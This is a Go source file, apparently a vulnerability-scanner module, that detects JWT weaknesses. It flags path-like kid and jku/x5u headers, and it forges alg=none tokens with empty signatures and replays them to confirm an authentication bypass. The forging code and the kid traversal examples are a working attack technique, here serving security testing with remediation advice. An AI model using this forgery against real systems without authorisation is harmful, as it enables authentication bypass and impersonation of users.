package vuln

// JWTDeep (v4 E1, register H-87): the header-claim attacks the structural
// analysis in auth.go cannot see. Two layers:
//
//  1. STRUCTURAL (deterministic, no requests): a token whose header carries
//     kid with path characters, or a key-location header (jku / x5u / jwk),
//     is a key-injection SURFACE - the server may resolve attacker-steered
//     key material. Reported as suspected with honest framing.
//  2. ACTIVE (differential): replay the endpoint with a forged alg=none
//     token (empty signature). Original-token replay = baseline; forged
//     replay = payload. Same status class as the original replay while an
//     anonymous request is rejected = the forged token was ACCEPTED - the
//     strongest possible confirmation, verified like any other candidate.

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"regexp"
	"strings"

	"github.com/IloveSinigang666/zerqon/internal/brain"
	"github.com/IloveSinigang666/zerqon/internal/core"
)

// JWTDeep runs after auth (phase 1); it reuses the same token discovery
// regex over page bodies and cookies.
type JWTDeep struct{}

func (JWTDeep) Name() string       { return "jwt_deep" }
func (JWTDeep) MinMode() core.Mode { return core.ModeActive }

var jwtTokenRe = regexp.MustCompile(`eyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}`)

type jwtFullHeader struct {
	Alg string `json:"alg"`
	Kid string `json:"kid"`
	Jku string `json:"jku"`
	X5u string `json:"x5u"`
}

func (JWTDeep) Run(ctx context.Context, mc *core.ModuleContext) error {
	// collect candidate tokens: page bodies + cookie jar values
	var tokens []string
	seen := map[string]bool{}
	add := func(tok string) {
		if tok != "" && !seen[tok] {
			seen[tok] = true
			tokens = append(tokens, tok)
		}
	}
	if probe, err := mc.FetchScoped(ctx, mc.Settings.Target); err == nil {
		for _, m := range jwtTokenRe.FindAllString(probe.Body, -1) {
			add(m)
		}
		// cookie jar tokens ride the response too
		for _, m := range jwtTokenRe.FindAllString(probe.Headers.Get("Set-Cookie"), -1) {
			add(m)
		}
	}
	if len(tokens) == 0 {
		return nil
	}
	brain.Reason(mc, "hypothesis", fmt.Sprintf("jwt_deep: %d token(s) discovered - structural header analysis + active alg=none acceptance probe", len(tokens)))

	for _, tok := range tokens {
		if ctx.Err() != nil {
			return nil
		}
		if err := jwtDeepAnalyze(ctx, mc, mc.Settings.Target, tok); err != nil {
			return err
		}
	}
	return nil
}

func jwtDeepAnalyze(ctx context.Context, mc *core.ModuleContext, base, token string) error {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return nil
	}
	var h jwtFullHeader
	if hb, err := base64.RawURLEncoding.DecodeString(parts[0]); err == nil {
		_ = json.Unmarshal(hb, &h)
	}

	// ---- layer 1: structural key-location surface (deterministic) ----
	if looksPathLike(h.Kid) {
		if err := mc.AddFinding(ctx, &core.Candidate{
			Title:    "JWT kid header looks path-like - key-injection surface",
			Severity: core.SevHigh,
			Asset:    "/", URL: base, Kind: "jwt-kid-pathlike",
			Description:   fmt.Sprintf("The JWT's kid header (%q) carries path characters. Servers that resolve kid as a file path or SQL value are exposed to key-confusion and traversal (kid=../../dev/null, kid SQLi). The token itself is shown as evidence; acceptance requires the active check below.", h.Kid),
			Remediation:   "Treat kid as an allowlisted identifier, never a path or SQL fragment; reject tokens whose kid is not in the server's key set.",
			Deterministic: true,
			Prior:         0.55,
			Baseline:      &core.Probe{Status: 200, Body: ""},
			Payload:       &core.Probe{Status: 200, Body: "header.kid=" + h.Kid},
			Reasoning: []string{
				"hypothesis: kid is resolved against the filesystem or a store without allowlisting",
				"observation: kid carries path characters (" + h.Kid + ")",
				"conclusion: key-injection surface - active acceptance probe follows",
			},
		}); err != nil {
			return err
		}
	}
	if h.Jku != "" || h.X5u != "" {
		loc := h.Jku
		if loc == "" {
			loc = h.X5u
		}
		if err := mc.AddFinding(ctx, &core.Candidate{
			Title:    "JWT carries a key-location header (jku/x5u)",
			Severity: core.SevHigh,
			Asset:    "/", URL: base, Kind: "jwt-key-location",
			Description:   fmt.Sprintf("The JWT header points at a key location (%q). If the server fetches keys from that location without pinning, an attacker hosting their own JWKS forges tokens. Verified exploitation needs a hosted key - reported as a surface with the token as evidence.", loc),
			Remediation:   "Never fetch verification keys from token-controlled URLs; pin the JWKS server-side.",
			Deterministic: true,
			Prior:         0.55,
			Baseline:      &core.Probe{Status: 200, Body: ""},
			Payload:       &core.Probe{Status: 200, Body: "header=" + loc},
		}); err != nil {
			return err
		}
	}

	// ---- layer 2: active alg=none acceptance differential ----
	return jwtNoneAcceptance(ctx, mc, base, token, parts)
}

// looksPathLike: path traversal, absolute path, or URL scheme in kid.
func looksPathLike(kid string) bool {
	if kid == "" {
		return false
	}
	return strings.Contains(kid, "..") || strings.Contains(kid, "/") ||
		strings.Contains(kid, "\\") || strings.Contains(kid, "://")
}

// forgedNoneToken rebuilds the token with alg=none and an empty signature,
// preserving the original claims.
func forgedNoneToken(parts []string) string {
	hdr := `{"alg":"none","typ":"JWT"}`
	return base64.RawURLEncoding.EncodeToString([]byte(hdr)) + "." + parts[1] + "."
}

func jwtNoneAcceptance(ctx context.Context, mc *core.ModuleContext, base, token string, parts []string) error {
	if !mc.CanRequest(ctx) {
		return nil
	}
	withToken := func(tok string) map[string]string {
		return map[string]string{
			"Authorization": "Bearer " + tok,
			"Cookie":        "session=" + tok,
		}
	}
	// 1. anonymous: is the endpoint auth-gated at all?
	anon, err := mc.Client.Do(ctx, "GET", base, nil, nil)
	if err != nil {
		return nil
	}
	if anon.Status < 400 {
		// public endpoint: acceptance proves nothing - skip honestly
		brain.Reason(mc, "belief", "jwt_deep: endpoint answers without credentials - alg=none acceptance there proves nothing, skipping")
		return nil
	}
	// 2. original token replay: the authenticated baseline
	if !mc.CanRequest(ctx) {
		return nil
	}
	orig, err := mc.Client.Do(ctx, "GET", base, nil, withToken(token))
	if err != nil {
		return nil
	}
	if orig.Status >= 400 {
		// even the real token is rejected here (or the endpoint is not the
		// token's audience) - acceptance probing would be noise
		brain.Reason(mc, "belief", fmt.Sprintf("jwt_deep: original token rejected at %s (%d) - not this token's audience, skipping", base, orig.Status))
		return nil
	}
	// 3. forged token: alg=none, empty signature, claims preserved
	if !mc.CanRequest(ctx) {
		return nil
	}
	forged := forgedNoneToken(parts)
	resp, err := mc.Client.Do(ctx, "GET", base, nil, withToken(forged))
	if err != nil {
		return nil
	}
	if resp.Status < 400 && resp.Status/100 == orig.Status/100 {
		brain.Reason(mc, "conclusion", fmt.Sprintf("jwt_deep: forged alg=none token accepted at %s (%d like the original) - signature verification is bypassable", base, resp.Status))
		return mc.AddFinding(ctx, &core.Candidate{
			Title:    "JWT signature verification bypassable (forged alg=none token accepted)",
			Severity: core.SevCritical,
			Asset:    base, URL: base, Kind: "jwt-none-accepted",
			Description: fmt.Sprintf("A token forged with alg=none and an EMPTY signature was accepted at %s exactly like the legitimate token (both %d, anonymous %d). Signature verification can be bypassed by anyone - full authentication bypass.", base, resp.Status, anon.Status),
			Remediation: "Pin the expected algorithm server-side (never read alg from the token); reject alg=none and empty signatures unconditionally.",
			Prior:       0.9,
			// identical body IS the signal here (acceptance, not a body diff)
			SimilarOK: true,
			Baseline:  &core.Probe{Status: orig.Status, Body: orig.Body},
			Payload:   &core.Probe{Status: resp.Status, Headers: resp.Headers, Body: resp.Body},
			Resend: func(rctx context.Context) (*core.Probe, error) {
				return mc.Client.Do(rctx, "GET", base, nil, withToken(forgedNoneToken(strings.Split(token, "."))))
			},
			Reasoning: []string{
				"hypothesis: the server trusts the token's alg header",
				fmt.Sprintf("observation: anonymous %d, original %d, forged alg=none %d", anon.Status, orig.Status, resp.Status),
				"conclusion: forged token accepted - authentication bypass",
			},
		})
	}
	brain.Reason(mc, "belief", fmt.Sprintf("jwt_deep: forged token rejected at %s (%d) - signature verification holds for this endpoint", base, resp.Status))
	return nil
}
